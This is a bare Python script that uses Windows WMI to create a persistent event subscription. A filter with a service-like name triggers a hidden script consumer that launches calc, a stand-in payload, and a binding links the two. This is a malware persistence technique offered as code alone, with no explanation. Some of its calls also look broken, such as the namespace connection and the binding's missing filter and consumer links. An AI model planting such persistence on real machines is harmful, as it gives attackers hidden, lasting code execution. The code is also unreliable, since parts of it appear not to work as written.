import win32com.client

ws = win32com.client.Dispatch('WbemScripting.SWbemNamedValueSet')
svc = win32com.client.Dispatch('WbemScripting.SWbemServices').Get('root\\subscription')
filt = svc.Get('__EventFilter').SpawnInstance_()
filt.Name = 'SvcFilter'
filt.Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_ComputerSystem'"
filt.Put_(ws)
cons = svc.Get('ActiveScriptEventConsumer').SpawnInstance_()
cons.Name = 'SvcConsumer'
cons.ScriptText = 'CreateObject("WScript.Shell").Run "calc", 0, False'
cons.Put_(ws)
bnd = svc.Get('__FilterToConsumerBinding').SpawnInstance_()
bnd.Put_(ws)
